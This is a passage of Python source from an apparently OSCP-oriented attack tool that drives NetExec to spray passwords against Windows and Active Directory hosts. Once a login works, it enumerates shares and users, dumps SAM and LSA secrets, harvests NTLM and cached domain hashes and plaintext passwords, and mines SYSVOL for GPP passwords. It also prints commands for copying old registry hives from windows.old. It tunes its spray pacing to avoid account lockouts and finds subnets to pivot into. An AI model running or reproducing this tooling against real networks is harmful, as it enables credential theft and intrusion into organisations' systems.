        # In recon-only mode (no creds) the nmap ports already list the services,
        # so the "PROTO service detected" lines are just noise — skip them.
        if not lines and proto in self.protocols and not self.recon_only:
            message = f"{proto.upper()} service detected"
            if not had_output:
                message += " (no nxc output)"
            lines.append(("[*]", message))
        return lines, successes, target_info

    # ── anon SMB probe ─────────────────────────────────────────────────
    def _scan_anon_smb(self, target, target_ip, hostname,
                       show_progress: bool = True) -> tuple[list[str],bool]:
        cmd = ["nxc","smb",target,"-u","","-p","",
               "--timeout",str(NETEXEC_TIMEOUT),"--log",self.log_file]
        try:
            stdout, stderr, timed_out = self._run_proc(cmd, SUBPROCESS_TIMEOUT)
        except InterruptedError:
            return [], False
        if timed_out: return ["[!] Anonymous SMB check timed out"], False
        out_lines: list[str] = []; success = False
        for raw in stdout.split("\n"):
            line = raw.strip()
            if not line: continue
            out_lines.append(line)
            marker, msg = parse_nxc_line(line)
            if marker == "[+]":
                success = True
                if show_progress:
                    self._say("SMB", target_ip, 445, hostname, "[+]",
                              msg + " (anonymous)", target)
        if stderr and not stdout and not _is_nxc_usage(stderr):
            for raw in stderr.split("\n"):
                if raw.strip(): out_lines.append(raw.strip())
        return out_lines, success

    # ── auto-enum shares ───────────────────────────────────────────────
    def _auto_enum_shares(self, ip: str, hostname: str) -> list[str]:
        """Run nxc smb --shares with null session and return share lines."""
        cmd = ["nxc","smb",ip,"-u","","-p","","--shares",
               "--timeout",str(NETEXEC_TIMEOUT)]
        try:
            stdout, _, timed_out = self._run_proc(cmd, SUBPROCESS_TIMEOUT)
        except InterruptedError:
            return []
        if timed_out: return ["[!] share enum timed out"]
        lines = []
        for raw in stdout.split("\n"):
            marker, msg = parse_nxc_line(raw.strip())
            if marker in ("[+]","[*]") and ("READ" in msg or "WRITE" in msg or
                                             "SHARE" in msg.upper() or
                                             "print" in msg.lower()):
                lines.append(msg)
        return lines

    # harvest regexes (shared)
    _SAM_RE = re.compile(r"[A-Za-z0-9._$\\-]+:\d+:[a-f0-9]{32}:[a-f0-9]{32}:::")
    _LSA_RE = re.compile(r"^([^\s:]+):([a-f0-9]{32}):([a-f0-9]{32}):::")
    _DCC2_RE = re.compile(r"\$DCC2\$\S+")
    _IPV4_RE = re.compile(r"\b(\d{1,3}(?:\.\d{1,3}){3})\b")
    _LSA_KEYS = ("aes256-cts", "aes128-cts", "des-cbc", "plain_password_hex",
                 "dpapi_machinekey", "dpapi_userkey", "NL$KM")

    @staticmethod
    def _windows_old_lines(ip: str, s: "Success", spider_out: str) -> list[str]:
        """If a C$ spider confirmed C:\\windows.old, return the finding + the exact
        offline-hive dump commands; else []. A previous install's SAM/SYSTEM hold
        local creds a live --sam dump never sees (often still valid elsewhere)."""
        if not re.search(r"windows\.old", spider_out, re.I):
            return []
        cf = f"-H {s.secret}" if s.is_hash else f"-p {s.secret}"
        la = " --local-auth" if s.local_auth else ""
        hive = lambda f: (f"   nxc smb {ip} -u {s.user} {cf}{la} --share C$ "
                          f'--get-file "windows.old\\Windows\\System32\\config\\{f}" {f.lower()}.old')
        return [f"{YELLOW}-> C:\\windows.old PRESENT — a previous install's SAM/SYSTEM "
                f"hives (local creds --sam misses, often reused). Dump them offline:{RESET}",
                hive("SAM"), hive("SYSTEM"), hive("SECURITY"),
                "   impacket-secretsdump -sam sam.old -system system.old "
                "-security security.old LOCAL"]

    def _enrich(self, result: "TargetResult") -> None:
        """Run the post-hit credentialed enumeration on a result: shares on an
        anon/guest hit, and the full cred-enum ladder on a valid SMB login. Slow
        over a tunnel (non-admin steps time out), so spray calls this once at the
        end rather than inside every round."""
        if not self.auto_enum or self._stop.is_set():
            return
        if result.anon_smb or result.guests:
            result.share_lines = self._auto_enum_shares(result.real_ip, result.hostname)
        smb_ok = next((s for s in result.successes if s.protocol == "smb"), None)
        if smb_ok:
            result.cred_enum = self._cred_enum(
                result.real_ip, smb_ok, result, is_dc=result.is_dc)

    def _cred_enum(self, ip: str, s: Success, result: "TargetResult",
                   is_dc: bool = False) -> list[tuple[str, list[str]]]:
        """With a WINNING cred, pull data. Enumeration ladder by access level:
        any valid → shares/users/pass-pol/logged-on; DC → groups + SYSVOL GPP;
        admin (Pwn3d) → SAM/LSA dump + network interfaces (pivot discovery).
        Populates result.{domain_users,plaintext,loot_hashes,pivot_subnets}."""
        def base() -> list[str]:
            c = ["nxc", "smb", ip, "-u", s.user]
            if s.auth_type == AuthType.KERBEROS: c.append("--use-kcache")
            elif s.auth_type == AuthType.HASH:   c += ["-H", s.secret]
            else:                                c += ["-p", s.secret]
            if s.local_auth: c.append("--local-auth")
            return c + ["--timeout", str(NETEXEC_TIMEOUT)]
        checks = [("shares",          base() + ["--shares"]),
                  ("users",           base() + ["--users"]),
                  ("password policy",  base() + ["--pass-pol"]),
                  ("logged-on users", base() + ["--loggedon-users"]),
                  ("network interfaces", base() + ["--interfaces"])]
        if is_dc and not s.local_auth:
            checks += [("groups",                base() + ["--groups"]),
                       ("GPP passwords (SYSVOL)", base() + ["-M", "gpp_password"]),
                       ("GPP autologin (SYSVOL)", base() + ["-M", "gpp_autologin"])]
        if s.is_admin:
            checks += [("SAM hashes (local)",   base() + ["--sam"]),
                       ("LSA secrets",          base() + ["--lsa"]),
                       # C:\windows.old holds a previous install's SAM/SYSTEM hives
                       # (pre-upgrade/reset local creds, often still valid elsewhere)
                       # that a live --sam dump misses. Confirm it's actually there,
                       # then the report hands over the offline-dump commands.
                       ("windows.old", base() + ["--spider", "C$",
                                                 "--pattern", "windows.old", "--depth", "2"])]
        out: list[tuple[str, list[str]]] = []
        tunneled = self._link_tunneled(ip)
        for label, cmd in checks:
            if self._stop.is_set(): break
            with self._progress_lock:
                self._phase = f"enum {ip}: {label}"
                self._redraw()
            # Retry over a tunnel: a dropped --interfaces / --shares probe is
            # how the pivot subnet and share list went missing on a lossy link.
            try: so, _, timed = self._run_nxc_probe(cmd, tunneled)
            except InterruptedError: break
            if timed: continue
            lines = [l for l in self._parse_nxc_findings(so)
                     if not set(l) <= set("- ") and not _is_nxc_noise(l)]

            # ── per-module clean parsing ──
            if label == "shares":
                lines = [l for l in lines
                         if not (l.split()[:1] == ["Share"] and "Permissions" in l)]
                cf = f"-H {s.secret}" if s.is_hash else f"-p {s.secret}"
                la = " --local-auth" if s.local_auth else ""
                def readable(names):
                    return [l.split()[0] for l in lines
                            if l.split() and l.split()[0].upper() in names
                            and re.search(r"\bREAD|\bWRITE", l)]
                # 1) NON-default readable shares — where custom loot hides (every box)
                custom = [l.split()[0] for l in lines
                          if l.split() and l.split()[0].upper() not in STANDARD_SHARES
                          and re.search(r"\bREAD|\bWRITE", l)]
                if custom:
                    lines.append(f"{YELLOW}-> non-default readable share(s): "
                                 f"{', '.join(custom)}  — spider for creds/configs:{RESET}")
                    lines.append(f"   nxc smb {ip} -u {s.user} {cf}{la} -M spider_plus "
                                 f"-o DOWNLOAD_FLAG=True")
                # 2) SYSVOL / NETLOGON — default, but classic cred stashes (GPP
                #    cpassword, autologin, logon scripts). Flag if readable.
                sv = readable({"SYSVOL", "NETLOGON"})
                if sv:
                    lines.append(f"{YELLOW}-> {', '.join(sv)} readable — classic cred stash "
                                 f"(GPP cpassword, autologin, logon scripts):{RESET}")
                    lines.append(f"   nxc smb {ip} -u {s.user} {cf}{la} -M gpp_password -M gpp_autologin")
                    lines.append(f"   nxc smb {ip} -u {s.user} {cf}{la} -M spider_plus "
                                 f"-o DOWNLOAD_FLAG=True   # also pulls logon scripts (.bat/.ps1/.vbs)")
            elif label == "users":
                names = self._clean_usernames(lines)
                result.domain_users = sorted(set(result.domain_users) | set(names))
                lines = ([f"{len(names)} users: " + ", ".join(names[:12])
                          + ("…" if len(names) > 12 else "")] if names else [])
            elif label == "password policy":
                lines = self._pass_pol_summary(so)
            elif label == "network interfaces":
                lines = self._parse_interfaces(so, ip, result)
            elif label == "SAM hashes (local)":
                for l in lines:
                    if self._SAM_RE.search(l):
                        result.loot_hashes.append(self._SAM_RE.search(l).group(0))
            elif label == "LSA secrets":
                before_pt = set(result.plaintext)
                before_h  = set(result.loot_hashes)
                self._harvest_lsa(so, result)
                # also catch secrets nxc printed to stdout (not just the files)
                for l in self._parse_nxc_findings(so):
                    if self._SAM_RE.search(l):
                        result.loot_hashes.append(self._SAM_RE.search(l).group(0))
                    elif self._DCC2_RE.search(l):          # cached domain cred = crackable hash
                        result.loot_hashes.append(self._DCC2_RE.search(l).group(0))
                    elif self._LSA_RE.match(l):
                        result.loot_hashes.append(self._LSA_RE.match(l).group(0))
                    elif (":" in l and not any(k in l for k in self._LSA_KEYS)
                          and "$" not in l.split(":", 1)[1]   # not a $DCC2$/$krb5$ hash
                          and " " not in l.split(":")[0]
                          and not re.fullmatch(r"[0-9a-fA-F]{32,}", l.split(":",1)[1].strip() or "x")):
                        result.plaintext.append(l.strip())
                result.plaintext   = list(dict.fromkeys(result.plaintext))
                result.loot_hashes = list(dict.fromkeys(result.loot_hashes))
                np = len(set(result.plaintext) - before_pt)
                nh = len(set(result.loot_hashes) - before_h)
                bits = []
                if np: bits.append(f"{np} PLAINTEXT")
                if nh: bits.append(f"{nh} hash(es)")
                lines = [f"harvested: {', '.join(bits)} → see loot"] if bits else ["dumped (no usable secrets)"]
            elif label.startswith("GPP"):
                lines = [l for l in lines
                         if re.search(r"(?i)\b(?:user(?:name)?s?|pass(?:word)?s?|"
                                      r"cpassword|credential|accountname|runas|"
                                      r"domains?)\b", l)]
                for l in lines:
                    if re.search(r"(?i)password", l):
                        result.plaintext.append(l)
            elif label == "windows.old":
                # Only surface it if the spider actually found windows.old on C$ —
                # a confirmed hit, with the exact offline-hive dump to run next.
                lines = self._windows_old_lines(ip, s, so)
                if lines:
                    result.windows_old = True

            if lines:
                out.append((label, lines))
            elif _nxc_errored(so):
                out.append((label, ["[enumeration error — see raw nxc log]"]))
        with self._progress_lock:
            self._phase = ""
        return out

    @staticmethod
    def _clean_usernames(lines: list[str]) -> list[str]:
        names = []
        for l in lines:
            tok = l.split()[0] if l.split() else ""
            if (re.fullmatch(r"[A-Za-z0-9._-]{1,64}", tok)
                    and not tok.startswith(("-", "["))
                    and tok.lower() not in ("username", "share", "permissions")):
                names.append(tok)
        return names

    @staticmethod
    def _pass_pol_summary(stdout: str) -> list[str]:
        thr = ""; minlen = ""
        for raw in _ANSI_RE.sub("", stdout).splitlines():
            m = re.search(r"Account Lockout Threshold:\s*(\S+)", raw, re.I)
            if m: thr = m.group(1)
            m = re.search(r"Minimum password length:\s*(\d+)", raw, re.I)
            if m: minlen = m.group(1)
        if not thr and not minlen:
            return []
        if thr.lower() in ("none", "0", ""):
            return [f"no lockout — spray freely" + (f" (min len {minlen})" if minlen else "")]
        return [f"LOCKOUT {thr} attempts (min len {minlen or '?'}) — use --spray"]

    @staticmethod
    def _parse_lockout(stdout: str) -> tuple[int | None, int | None]:
        """Read a password policy (nxc --pass-pol) and return
        (threshold, reset_window_minutes).

        threshold: 0 means lockout is disabled, N>0 is the bad-password count
                   that locks an account, None means the policy wasn't found.
        window:    minutes the DC counts bad passwords over before the counter
                   resets (the "observation window"), or None if unreadable.
        """
        thr: int | None = None
        win: int | None = None
        for raw in _ANSI_RE.sub("", stdout).splitlines():
            m = re.search(r"Account Lockout Threshold:\s*(\S+)", raw, re.I)
            if m:
                v = m.group(1).strip().lower()
                # A recognised "off" word is 0 (no lockout); a value with digits
                # is that number; anything else that matched the line (e.g. "N/A"
                # on an odd DC/nxc build) is UNKNOWN, not "no lockout" — return
                # None so the caller stays conservative instead of going full-speed.
                thr = 0 if v in ("none", "0", "disabled", "") else \
                      (int(re.sub(r"\D", "", v)) if re.search(r"\d", v) else None)
            # Observation window appears under a few names across nxc/DC versions.
            m = re.search(r"(?:Reset Account Lockout Counter|Account Lockout "
                          r"(?:Observation )?Window)[^:]*:\s*(.+)", raw, re.I)
            if m:
                txt = m.group(1).strip()
                hm = re.search(r"(\d+)\s*hour", txt, re.I)
                mm = re.search(r"(\d+)\s*min",  txt, re.I)
                dur = re.search(r"(\d+):(\d+):(\d+)", txt)   # H:MM:SS form
                if hm or mm:
                    win = (int(hm.group(1)) * 60 if hm else 0) + (int(mm.group(1)) if mm else 0)
                elif dur:
                    win = int(dur.group(1)) * 60 + int(dur.group(2))
                elif re.fullmatch(r"\d+", txt):
                    win = int(txt)               # bare number: assume minutes
        return thr, win

    def _tune_for_oscp_link(self) -> None:
        """OSCP links — the exam VPN (tun0) AND the ligolo pivots to the internal
        AD — have no account lockout. So don't throttle: run the fast creds-first
        spray with no delay (so the top-5000/full-on-hit scan and deferred enum
        still apply and a pivot never gets the big all-ports scan), and let the
        pivot's link calibration size the concurrency. A direct LAN keeps the
        lockout-aware default (a real/home AD may lock). Honours an explicit
        --spray / --no-ad / --spray-delay / --deep (left untouched)."""
        if (not self.targets or self.no_ad or self.spray
                or self._user_spray_delay != 0 or self.recon_only or not self.creds):
            return
        dev, _ = _route_to(self.targets[0])
        if dev == "tun0" or _is_pivot_dev(dev):
            self.spray = True
            self.spray_delay = 0
            self._policy_known = True      # no lockout here: skip the pre-flight read + re-check
            self._lockout_active = False   # OSCP link: no lockout, so no paced mode
            if getattr(self, "verbose", False):
                where = "exam VPN (tun0)" if dev == "tun0" else f"pivot tunnel ({dev})"
                print_info("[*]", f"{where} — no lockout (OSCP); fast spray, no delay, "
                                  f"link-calibrated  (--no-ad / --spray-delay to change)")

    def _lockout_preflight(self) -> None:
        """Best-effort read of the domain password policy *before* any auth
        testing, so the default run picks the fastest SAFE mode:

            no lockout (threshold 0) -> stay parallel (fast)
            lockout N                -> spray, round delay derived from N, the
                                        observation window and how many creds
                                        we have; single-protocol per round if
                                        one round of every open AD proto would
                                        already risk the account
            policy unreadable        -> conservative spray (assume lockout)

        Skipped with --no-ad, in recon-only mode, if the user already chose
        --spray, or if SMB isn't in scope (nothing to read --pass-pol against).
        """
        if (self.no_ad or self.recon_only or self.spray
                or "smb" not in self.protocols):
            # the auto exam-VPN skip prints its own line; only the explicit
            # --no-ad needs announcing here
            if self.no_ad and not self._auto_no_ad and not self.quiet:
                print_info("[*]", "--no-ad: skipping lockout check, full-speed parallel")
            return

        # Ask a host the shared discovery already found with SMB open.
        probe_host = next((h for h, protos in self._live_hosts().items()
                           if "smb" in protos), None)
        if not probe_host:
            return   # no SMB in reach — leave the default (parallel) alone

        # Try the cheapest reads first: a null then a guest session cost no
        # account's bad-password counter. Only fall back to a real cred (one
        # attempt, SMB only) if anonymous policy reads are blocked.
        attempts = [("", "", "null session"), ("guest", "", "guest")]
        if self.creds:
            c0 = self.creds[0]
            if not c0.is_hash and not c0.is_kerberos:
                attempts.append((c0.user, c0.secret, f"cred {c0.user}"))

        print_info("[*]", f"lockout pre-flight — reading password policy from {probe_host} ...")
        thr = win = None
        for user, secret, how in attempts:
            if self._stop.is_set():
                return
            cmd = ["nxc", "smb", probe_host, "-u", user, "-p", secret,
                   "--pass-pol", "--timeout", str(NETEXEC_TIMEOUT), "--log", self.log_file]
            if self.domain and user not in ("", "guest"):
                cmd.extend(["-d", self.domain])
            try:
                out, _, timed = self._run_proc(cmd, SUBPROCESS_TIMEOUT)
            except InterruptedError:
                return
            if timed:
                continue
            thr, win = self._parse_lockout(out)
            if thr is not None:
                break   # got a policy

        if thr is None:
            # Unreadable means we know the least, so pace as if a tight lockout
            # were in force — single-proto + a host-aware, window-sized delay via
            # the shared sizer — not a flat 1s that does nothing against a
            # minutes-long lockout window. The first valid cred re-reads the real
            # policy and relaxes (or tightens) from here.
            note = self._size_spray_cadence(
                CONSERVATIVE_ASSUMED_THRESHOLD, None, max(1, len(self.creds)))
            self.spray_delay = max(self.spray_delay, CONSERVATIVE_SPRAY_DELAY)
            print_info("[!]", "could not read password policy — assuming lockout "
                              f"(threshold ~{CONSERVATIVE_ASSUMED_THRESHOLD}; {note}). "
                              "Will re-check on the first valid cred (--no-ad to skip).")
            return   # _policy_known stays False: re-check once a cred lands

        self._policy_known = True
        if thr == 0:
            self._lockout_active = False
            print_info("[+]", "no lockout policy — running fast parallel mode")
            return

        note = self._size_spray_cadence(thr, win, max(1, len(self.creds)))
        print_info("[+]", f"lockout detected ({note}) — spray mode")

    def _dom_host_count(self) -> int:
        """How many live hosts a domain credential is authenticated against in
        one round. A domain account's badPwdCount is domain-wide, so every such
        host in a round counts toward the SAME lockout: the per-round cost is
        per-protocol x this, not per-protocol alone. Local-auth attempts hit each
        host's own SAM counter and don't aggregate, so they're not counted here.
        Falls back to 1 before discovery has run (single-host assumption)."""
        alive = getattr(self, "_alive", None) or {}
        n = sum(1 for protos in alive.values()
                if any(p in WINDOWS_PROTOS for p in protos))
        return max(1, n)

    def _size_spray_cadence(self, thr: int, win: int | None, rounds: int) -> str:
        """Enable spray and size the round cadence to a lockout policy for
        `rounds` remaining credential rounds. Sets spray / spray_delay /
        single-proto / _lockout_active and returns a human-readable note. Never
        paces below the delay the user asked for. Shared by the pre-flight and
        the mid-spray re-check so both reason about lockout identically."""
        import math
        self.spray = True
        self._lockout_active = True
        window  = win or LOCKOUT_DEFAULT_WINDOW
        allowed = max(1, thr - LOCKOUT_SAFE_MARGIN)
        ad_open = [p for p in self.protocols if p in WINDOWS_PROTOS]
        per_proto = max(1, len(ad_open))
        # A round sprays one cred across EVERY live host, and for a domain account
        # those attempts all land on the same domain-wide badPwdCount. So the real
        # per-account cost of a round is per_proto x live-hosts, not per_proto —
        # ignoring the host factor is what let a multi-host /24 spray lock an
        # account while the pacing still reported "safe".
        dom_hosts = self._dom_host_count()
        if per_proto * dom_hosts > allowed:
            # Full multi-proto cost blows the budget — drop to one protocol per
            # round (the cheapest lever). The round still sprays every host, so
            # the cost floor is dom_hosts attempts; it can't go below that here.
            self._spray_single_proto = True
            self._primary_proto = "smb" if "smb" in ad_open else (ad_open[0] if ad_open else "smb")
            per_round = dom_hosts
        else:
            self._spray_single_proto = False
            per_round = per_proto * dom_hosts
        unsafe = per_round > allowed   # even a single round exceeds the budget
        rounds_per_window = max(1, allowed // per_round)
        delay = 0 if rounds <= rounds_per_window else \
            int(math.ceil(window * 60 / rounds_per_window))
        self.spray_delay = max(self._user_spray_delay, delay)

        detail = (f"threshold {thr}, window {window}m" if win
                  else f"threshold {thr}, window ~{window}m (assumed)")
        note = detail
        if dom_hosts > 1:
            note += f", {dom_hosts} domain hosts/round"
        if self._spray_single_proto:
            note += f", 1 proto/round ({self._primary_proto})"
        note += (f", {self.spray_delay}s between rounds" if self.spray_delay
                 else ", no delay needed")
        if unsafe:
            note += (f" — WARNING: one round costs {per_round} attempts/account > "
                     f"{allowed} safe; a multi-host domain spray can't be paced "
                     f"lockout-safe at threshold {thr} (spray one host at a time, "
                     f"or --no-ad if this link has no lockout)")
        return note

    def _recheck_policy_with_cred(self, s: "Success", host: str, rounds_left: int) -> None:
        """A valid credential just landed — read the real password policy with
        it and retune the remaining spray rounds. The pre-flight had to guess
        (conservative) because no null/guest/offered cred could read the policy;
        now we can. Matches the hit's scope (--local-auth for a local account,
        domain otherwise), since that's the policy governing it. Latches only on
        a SUCCESSFUL read, so a non-admin hit that can't read it doesn't stop a
        later admin/Pwn3d hit from retuning the pacing."""
        self._policy_attempts += 1
        cmd = ["nxc", "smb", host, "-u", s.user]
        if s.auth_type == AuthType.HASH:       cmd += ["-H", s.secret]
        elif s.auth_type == AuthType.KERBEROS: cmd += ["--use-kcache"]
        else:                                  cmd += ["-p", s.secret]
        if s.local_auth:  cmd.append("--local-auth")
        elif self.domain: cmd += ["-d", self.domain]
        cmd += ["--pass-pol", "--timeout", str(NETEXEC_TIMEOUT), "--log", self.log_file]
        try:
            out, _, timed = self._run_proc(cmd, SUBPROCESS_TIMEOUT)
        except InterruptedError:
            return
        if timed:
            return
        thr, win = self._parse_lockout(out)
        if thr is None:
            return   # this cred couldn't read it — leave the door open for a later hit
        self._policy_known = True   # latch only now that we've actually read a policy
        old = self.spray_delay
        self._clear_progress()
        if thr == 0:
            self.spray_delay = self._user_spray_delay
            self._spray_single_proto = False
            self._lockout_active = False
            print_info("[+]", f"policy via {s.user}: no lockout — dropping delay "
                              f"{old}s→{self.spray_delay}s, full speed for the rest")
        else:
            note = self._size_spray_cadence(thr, win, max(1, rounds_left))
            print_info("[+]", f"policy via {s.user}: {note} "
                              f"(delay {old}s→{self.spray_delay}s)")

    def _parse_interfaces(self, stdout: str, host_ip: str,
                          result: "TargetResult") -> list[str]:
        pivots, shown = set(), []
        for raw in _ANSI_RE.sub("", stdout).splitlines():
            # --interfaces prints "- IPv4: 10.1.2.3"; the old registry module
            # printed a "|" table. Read both, nothing else (the SMB prefix on
            # every line carries the scanned IP and must not count).
            if "ipv4:" in raw.lower():
                raw = raw.lower().split("ipv4:", 1)[1]
            elif "|" not in raw or "-IP Address-" in raw:
                continue
            for found in self._IPV4_RE.findall(raw):
                if found == host_ip or found.startswith(("255.", "0.", "127.")):
                    continue
                if re.sub(r"\.\d+$", "", found) != re.sub(r"\.\d+$", "", host_ip):
                    pivots.add(found)
        if pivots:
            subnets = sorted({re.sub(r"\.\d+$", ".0/24", p) for p in pivots})
            result.pivot_subnets = sorted(set(result.pivot_subnets) | set(subnets))
            return [f"DUAL-HOMED → pivot subnet(s): {', '.join(subnets)} "
                    f"(via {', '.join(sorted(pivots))})"]
        return ["single subnet"]

    def _harvest_lsa(self, stdout: str, result: "TargetResult") -> None:
        """Follow nxc's --lsa .secrets/.cached files and pull plaintext +
        machine hash + DCC2, which --lsa only writes to disk, not stdout."""
        paths = re.findall(r"(/\S+\.(?:secrets|cached))", _ANSI_RE.sub("", stdout))
        for path in paths:
            if not os.path.exists(path):
                continue
            try:
                data = open(path, encoding="utf-8", errors="replace").read().splitlines()
            except OSError:
                continue
            for ln in data:
                ln = _ANSI_RE.sub("", ln).strip()
                if not ln:
                    continue
                if self._SAM_RE.search(ln):
                    result.loot_hashes.append(self._SAM_RE.search(ln).group(0)); continue
                if self._DCC2_RE.search(ln):
                    result.loot_hashes.append(self._DCC2_RE.search(ln).group(0)); continue
                lm = self._LSA_RE.match(ln)
                if lm:
                    result.loot_hashes.append(lm.group(0)); continue
                if any(k in ln for k in self._LSA_KEYS):
                    continue
                if ":" in ln:
                    name, _, val = ln.partition(":")
                    if (name and val and " " not in name.strip()
                            and not re.fullmatch(r"[0-9a-fA-F]{32,}", val.strip())):
                        result.plaintext.append(f"{name.strip()}:{val.strip()}")

    def _nmap_future_for(self, target: str) -> Future:
        """One nmap Future per target, shared across callers and rounds.
        First caller submits; later callers (another spray round, another
        target worker on the same host) await the existing Future instead
        of firing a duplicate scan.

        Empty results aren't cached: in spray mode the pre-probe already
        confirmed open nxc ports on this host, so an empty nmap return
        means a transient first-round failure, not "nothing here". Caching
        that empty would leave every later round blind to the host's ports
        (observed on MS02: LOGINS block populated, PORTS block blank).
        """
        with self._nmap_futures_lock:
            fut = self._nmap_futures.get(target)
            if fut is not None and fut.done():
                try:
                    if not fut.result():  # empty list => transient; re-fire
                        fut = None
                except Exception:          # scan raised => retry
                    fut = None
            if fut is None:
                fut = self._nmap_pool.submit(self._nmap_scan, target)
                self._nmap_futures[target] = fut
            return fut

    # ── one target ─────────────────────────────────────────────────────
    def _scan_target(self, target: str,
                     preprobed_protos: list[str]|None = None,
                     show_progress: bool = True,
                     await_nmap: bool = True,
                     do_enum: bool = True) -> TargetResult:
        # await_nmap=False / do_enum=False: skip the slow service scan and the
        # credentialed enum here and let the caller run them later. Spray uses
        # this so the fast cred rounds aren't held hostage to either.
        result = TargetResult(target=target)
        start = time.time()

        if preprobed_protos is not None:
            open_protos = preprobed_protos
        elif self.no_port_probe:
            open_protos = list(self.protocols)
        else:
            open_protos = probe_protocols(target, self.protocols, **self._probe_kw())
        result.open_protocols   = open_protos
        result.closed_protocols = [p for p in self.protocols if p not in open_protos]

        # A host may be alive on a non-nxc port (web, DNS, SNMP, mail, db) even
        # with no nxc-protocol port open. Don't let the cheap protocol probe
        # alone decide liveness for a recon tool: when it finds nothing, run the
        # full nmap scan and surface whatever ports are actually open — the
        # per-port hints (zone transfer, SNMP walk, gobuster, ...) still apply.
        recon_ports: list[tuple[int, str, str]] = []
        if (self.nmap and not open_protos and not self.no_port_probe
                and not self._spray_nmap_hits_only and not self._stop.is_set()):
            try:
                fut = self._nmap_future_for(target)
                if show_progress: self._spin_nmap(fut, target)
                recon_ports = fut.result()
            except Exception:
                recon_ports = []

        # Deep service scan (nmap) runs in the background while the nxc protocol
        # scan happens — reveals web / non-standard ports the probe set misses.
        nmap_future = None
        if self.nmap and open_protos and not self._spray_nmap_hits_only and not self._stop.is_set():
            nmap_future = self._nmap_future_for(target)

        if not open_protos and not recon_ports:
            result.scanned = False; result.skipped_reason = "no open ports"
            return result
        if not open_protos:
            # no nxc protocol to authenticate against (web/DNS/mail/db/etc.) —
            # nothing to test, but show the discovered ports + next-step hints.
            result.nmap_ports = recon_ports
            result.elapsed = time.time() - start
            return result

        shared_identity = {
            "real_ip": target,
            "hostname": "",
            "domain": "",
        }
        _ip = target; _host = ""

        # Lockout-forced single-protocol spray: authenticate on just the primary
        # AD protocol so a round costs one bad-password attempt per account, not
        # one per open protocol. Other protocols still appear in the report and
        # get enumerated later with a confirmed-valid cred (no lockout cost).
        auth_protos = open_protos
        if (self._spray_single_proto and self.spray and not self.recon_only
                and self._primary_proto in open_protos):
            auth_protos = [self._primary_proto]

        tasks: list[tuple[str,bool]] = []
        for proto in auth_protos:
            tasks.append((proto, False))
            if proto in LOCAL_AUTH_PROTOS and not self.kerberos:
                tasks.append((proto, True))

        if show_progress:
            with self._progress_lock:
                self._done = 0; self._total = len(tasks); self._redraw()

        start = time.time()
        host_skip = threading.Event()

        with ThreadPoolExecutor(max_workers=max(2, self.workers)) as pool:
            anon_future = None
            if "smb" in open_protos and not self.kerberos and not self.recon_only:
                anon_future = pool.submit(self._scan_anon_smb, target, _ip, _host,
                                          show_progress)

            future_to_task = {
                pool.submit(self._scan_protocol, proto, target, scope,
                            shared_identity, host_skip, show_progress): (proto, scope)
                for proto, scope in tasks
            }
            for fut in as_completed(future_to_task):
                if self._stop.is_set(): break
                proto, scope = future_to_task[fut]
                key = f"{proto}-{'local' if scope else 'domain'}"
                try:
                    lines, successes, tinfo = fut.result()
                except Exception as exc:
                    lines = [("[!]", f"Task error: {exc}")]
                    successes = []; tinfo = ""
                    if self.debug:
                        import traceback; traceback.print_exc()
                result.protocol_lines[key] = lines
                # The host banner is SMB's when SMB answers (OS, domain, signing).
                # Otherwise the first protocol to answer supplies it, under its own name.
                tproto = future_to_task[fut][0]
                if tinfo and (not result.target_info or
                              (tproto == "smb" and result.target_info_proto != "smb")):
                    result.target_info = tinfo; result.target_info_proto = tproto
                for s in successes:
                    (result.guests if s.is_guest else result.successes).append(s)
                if show_progress:
                    with self._progress_lock:
                        self._done += 1; self._redraw()

            if anon_future is not None:
                try:
                    al, as_ = anon_future.result()
                except Exception as exc:
                    al = [f"[!] Anonymous SMB error: {exc}"]; as_ = False
                result.anon_smb_lines = al; result.anon_smb = as_

        with self.identity_lock:
            cached_ip = shared_identity["real_ip"]
            cached_host = shared_identity["hostname"]
            cached_domain = shared_identity["domain"]

        result.hostname = cached_host or extract_hostname(result.target_info)
        result.domain   = cached_domain or extract_domain(result.target_info)
        result.is_dc    = looks_like_dc(result.target_info)
        result.real_ip  = cached_ip or target

        if result.real_ip == target:
            for line in result.anon_smb_lines:
                ip = extract_ipv4(line)
                if ip: result.real_ip = ip; break

        # Credentialed enumeration (shares, logged-on, SAM/LSA, GPP). Slow over a
        # tunnel, so spray defers it (do_enum=False) and runs it once at the end
        # instead of stalling every round — and, with it, the policy re-check.
        if do_enum:
            self._enrich(result)

        # collect the background nmap service scan (unless the caller will do it
        # later — spray defers this so a slow full-port scan doesn't stall rounds)
        if nmap_future is not None and await_nmap:
            if show_progress: self._spin_nmap(nmap_future, target)
            try:
                result.nmap_ports = nmap_future.result()
            except Exception as exc:
                if self.debug:
                    import traceback; traceback.print_exc()

        # Union in ports the TCP probe proved open but nmap's -sV dropped under
        # tunnel packet loss. A port we authenticated against IS open, full
        # stop - so PORTS never hides e.g. LDAP 389 on a DC after a valid login.
        # Deferred-nmap callers augment once they've collected the scan.
        if self.nmap and await_nmap:
            self._augment_ports(result)

        result.elapsed = time.time() - start
        if show_progress:
            self._clear_progress()
        return result

    @staticmethod
    def _augment_ports(result: "TargetResult") -> None:
        """Add ports the TCP protocol probe confirmed open but nmap missed.
        nmap -sV can drop a port under packet loss on a lossy/latent tunnel;
        the probe hit the port directly, so it is open regardless. The port's
        service is the protocol name, versioned as probe-confirmed so it is
        never mistaken for a real nmap fingerprint."""
        have = {p for p, _, _ in result.nmap_ports}
        for proto in result.open_protocols:
            port = PROTOCOL_PORTS.get(proto)
            if port and port not in have:
                result.nmap_ports.append((port, proto, "confirmed open (nxc probe)"))
                have.add(port)
        result.nmap_ports.sort(key=lambda x: x[0])

    @staticmethod
    def _merge_round(ex: "TargetResult", r: "TargetResult") -> None:
        """Fold a later spray round's result for a host into the one kept
        from the first round. Round 1's cred (first in the list) usually
        fails, so its base result is empty for everything that needs a
        working login or a good nmap. Carry the richer values forward —
        otherwise the winning round's shares, loot, pivots and ports are
        silently lost."""
        ex.successes.extend(r.successes)
        ex.guests.extend(r.guests)
        ex.anon_smb = ex.anon_smb or r.anon_smb
        if r.target_info and not ex.target_info:
            ex.target_info  = r.target_info
            ex.target_info_proto = r.target_info_proto
            ex.hostname     = r.hostname
            ex.domain       = r.domain
            ex.is_dc        = r.is_dc
            ex.real_ip      = r.real_ip or ex.real_ip
        for k, lines in r.protocol_lines.items():
            ex.protocol_lines.setdefault(k, []).extend(lines)
        # "Richer wins", not "first non-empty": a later admin cred's enum
